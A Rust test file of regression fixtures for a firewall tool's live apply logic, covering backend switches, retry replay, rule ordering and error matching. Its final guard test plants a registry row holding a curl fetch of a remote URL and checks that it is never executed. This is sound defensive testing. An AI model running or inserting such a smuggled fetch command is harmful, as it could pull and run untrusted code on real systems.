//! DeepSeek shard-72 (live.rs second half) regression fixtures.

#[allow(dead_code)]
#[path = "../src/live.rs"]
mod live;
#[allow(dead_code)]
#[path = "../src/safe_open.rs"]
mod safe_open;
#[allow(dead_code)]
#[path = "../src/tx.rs"]
mod tx;

use live::*;
use std::fs;
use std::path::PathBuf;
use std::sync::atomic::{AtomicU32, Ordering};

fn root(tag: &str) -> PathBuf {
    static N: AtomicU32 = AtomicU32::new(0);
    let dir = std::env::temp_dir().join(format!(
        "abox-ds72-{tag}-{}-{}",
        std::process::id(),
        N.fetch_add(1, Ordering::SeqCst)
    ));
    let _ = fs::remove_dir_all(&dir);
    fs::create_dir_all(dir.join("etc/ddr")).unwrap();
    dir
}

fn seed(r: &std::path::Path, backend: &str, port: u16, src: &str) {
    fs::write(
        r.join(REGISTRY_REL),
        format!(
            "# backend={backend}\nspecified-ip|{backend}|{port}|tcp|{src}\n\
             specified-ip|{backend}|{port}|udp|{src}\n"
        ),
    )
    .unwrap();
}

fn spec443(src: &str) -> FwSpec {
    FwSpec::new(&[443], &[src.to_string()]).unwrap()
}

// 1. Switching TO ufw/firewalld must not delete matching rules in
//    the target backend: old.port_sources were owned by the OLD
//    backend only.
#[test]
fn switch_to_ufw_does_not_delete_target_backend_rules() {
    let r = root("sw-ufw");
    seed(&r, "iptables", 443, "203.0.113.7/32");
    let mut rec = RecordExecutor::new();
    apply_firewall_live(&r, FwBackend::Ufw, &spec443("198.51.100.9/32"), &mut rec).unwrap();
    let log = rec.log();
    // (The plan's own SSH delete+re-prepend is not a revoke.)
    assert!(
        !log.iter()
            .any(|l| l.contains("203.0.113.7") && l.contains("delete")),
        "revoked-source delete leaked into new backend: {log:?}"
    );
    assert!(
        !log.iter().any(|l| l.contains("delete deny")),
        "deny delete leaked into new backend: {log:?}"
    );
    let _ = fs::remove_dir_all(&r);
}

#[test]
fn switch_to_firewalld_does_not_delete_target_backend_rules() {
    let r = root("sw-fwd");
    seed(&r, "iptables", 443, "203.0.113.7/32");
    let mut rec = RecordExecutor::new();
    apply_firewall_live(
        &r,
        FwBackend::Firewalld,
        &spec443("198.51.100.9/32"),
        &mut rec,
    )
    .unwrap();
    let log = rec.log();
    assert!(
        !log.iter().any(|l| l.contains("--remove-rich-rule")),
        "revoke/legacy delete leaked into new backend: {log:?}"
    );
    let _ = fs::remove_dir_all(&r);
}

// 2. A failed post-cleanup must be replayable on retry: the new
//    registry alone no longer names the revoked source.
#[test]
fn failed_revoke_cleanup_replays_on_retry() {
    let r = root("pending");
    seed(&r, "firewalld", 443, "203.0.113.7/32");
    let mut rec = RecordExecutor::new().fail_on("firewall-cmd --remove-rich-rule", "backend down");
    assert!(apply_firewall_live(
        &r,
        FwBackend::Firewalld,
        &spec443("198.51.100.9/32"),
        &mut rec,
    )
    .is_err());
    // Retry the identical apply with a healthy backend.
    let mut rec = RecordExecutor::new();
    apply_firewall_live(
        &r,
        FwBackend::Firewalld,
        &spec443("198.51.100.9/32"),
        &mut rec,
    )
    .unwrap();
    let log = rec.log();
    assert!(
        log.iter().any(|l| l.contains("--remove-rich-rule")
            && l.contains("203.0.113.7/32")
            && l.contains("accept")),
        "revoked accept never re-deleted on retry: {log:?}"
    );
    let registry = fs::read_to_string(r.join(REGISTRY_REL)).unwrap();
    assert!(
        !registry.contains("pending-"),
        "pending rows not cleared after success: {registry}"
    );
    let _ = fs::remove_dir_all(&r);
}

// 3. Backend switch: new backend (with SSH accept) lands BEFORE
//    the old backend's chain/table is removed; a failing new
//    backend leaves the old SSH accept untouched.
#[test]
fn backend_switch_installs_new_before_removing_old() {
    let r = root("sw-order");
    seed(&r, "iptables", 443, "203.0.113.7/32");
    let mut rec = RecordExecutor::new();
    apply_firewall_live(
        &r,
        FwBackend::Nftables,
        &spec443("203.0.113.7/32"),
        &mut rec,
    )
    .unwrap();
    let log = rec.log();
    let nft = log.iter().position(|l| l.starts_with("nft -f")).unwrap();
    let del = log
        .iter()
        .position(|l| l.contains("-D INPUT -j ABOX"))
        .unwrap();
    assert!(nft < del, "old chain removed before new table: {log:?}");
    let _ = fs::remove_dir_all(&r);
}

#[test]
fn backend_switch_failure_keeps_old_ssh_accept() {
    let r = root("sw-fail");
    seed(&r, "iptables", 443, "203.0.113.7/32");
    let mut rec = RecordExecutor::new().fail_on("nft -f", "syntax error");
    assert!(apply_firewall_live(
        &r,
        FwBackend::Nftables,
        &spec443("203.0.113.7/32"),
        &mut rec,
    )
    .is_err());
    let log = rec.log();
    assert!(
        !log.iter()
            .any(|l| l.contains("ABOX") && l.contains("iptables")),
        "old backend torn down despite new-backend failure: {log:?}"
    );
    let _ = fs::remove_dir_all(&r);
}

// 3b. UFW execution order: SSH allow is prepended before any deny
//     (final order stays SSH, allows, denies).
#[test]
fn ufw_execution_prepends_ssh_before_deny() {
    let plan = generate(FwBackend::Ufw, &spec443("203.0.113.7/32"));
    let steps: Vec<String> = plan.steps.iter().map(|s| s.argv.join(" ")).collect();
    assert!(
        steps[0].contains("abox-ssh"),
        "first ufw step is not the SSH allow: {steps:?}"
    );
    let first_deny = steps.iter().position(|s| s.contains(" deny ")).unwrap();
    assert!(first_deny > 0, "{steps:?}");
}

// 4. A FIFO where the registry belongs must error, not hang.
#[test]
fn fifo_registry_errors_instead_of_hanging() {
    let r = root("fifo");
    let fifo = r.join(REGISTRY_REL);
    let st = std::process::Command::new("mkfifo")
        .arg(&fifo)
        .status()
        .unwrap();
    assert!(st.success());
    let mut rec = RecordExecutor::new();
    let err = apply_firewall_live(
        &r,
        FwBackend::Nftables,
        &spec443("203.0.113.7/32"),
        &mut rec,
    )
    .unwrap_err();
    assert!(
        err.to_string().contains("not a regular file"),
        "unexpected error: {err}"
    );
    let _ = fs::remove_dir_all(&r);
}

// 5. is_not_exist_error must not swallow real backend failures
//    whose text merely contains generic absence phrases.
#[test]
fn not_exist_error_is_precise() {
    let e = |m: &str| std::io::Error::other(m.to_string());
    // Real failures: NOT tolerated.
    for m in [
        "nft delete table inet abox failed: /usr/sbin/nft: error while loading \
         shared libraries: libnftables.so.1: cannot open shared object file: \
         No such file or directory",
        "iptables -F ABOX failed: iptables v1.8.7 (legacy): can't initialize \
         iptables table `filter': Table does not exist (do you need to insmod?)",
        "ufw --force delete deny proto tcp from any to any port 443 failed: \
         /usr/sbin/ufw: python3: not found",
        "firewall-cmd --remove-rich-rule=x failed: Error: FirewallD is not running",
        "iptables -D INPUT -j ABOX failed: iptables: Couldn't load target \
         `DROP':No such file or directory",
    ] {
        assert!(!is_not_exist_error(&e(m)), "swallowed real failure: {m}");
    }
    // Genuine already-absent: tolerated.
    for m in [
        "iptables -D INPUT -j ABOX failed: iptables: Bad rule (does a matching \
         rule exist in that chain?).",
        "iptables -F ABOX failed: iptables: No chain/target/match by that name.",
        "iptables -D INPUT -j ABOX failed: iptables: Couldn't load target \
         `ABOX':No such file or directory",
        "nft delete table inet abox failed: Error: No such file or directory",
        "ufw --force delete deny proto tcp from any to any port 443 failed: \
         ERROR: Could not delete non-existent rule",
        "firewall-cmd --remove-rich-rule=x failed: Error: NOT_ENABLED: \
         'rule ...' not enabled",
    ] {
        assert!(is_not_exist_error(&e(m)), "absent rule not tolerated: {m}");
    }
}

// Guard: a planted pending row naming a non-cleanup argv is never
// executed on replay.
#[test]
fn planted_pending_row_is_not_executed() {
    let r = root("planted");
    fs::write(
        r.join(REGISTRY_REL),
        "# backend=nftables\nspecified-ip|nftables|443|tcp|203.0.113.7/32\n\
         pending-post|curl|-fsSL|https://example.invalid/x\n",
    )
    .unwrap();
    let mut rec = RecordExecutor::new();
    apply_firewall_live(
        &r,
        FwBackend::Nftables,
        &spec443("203.0.113.7/32"),
        &mut rec,
    )
    .unwrap();
    assert!(
        !rec.log().iter().any(|l| l.contains("curl")),
        "planted pending argv executed: {:?}",
        rec.log()
    );
    let _ = fs::remove_dir_all(&r);
}
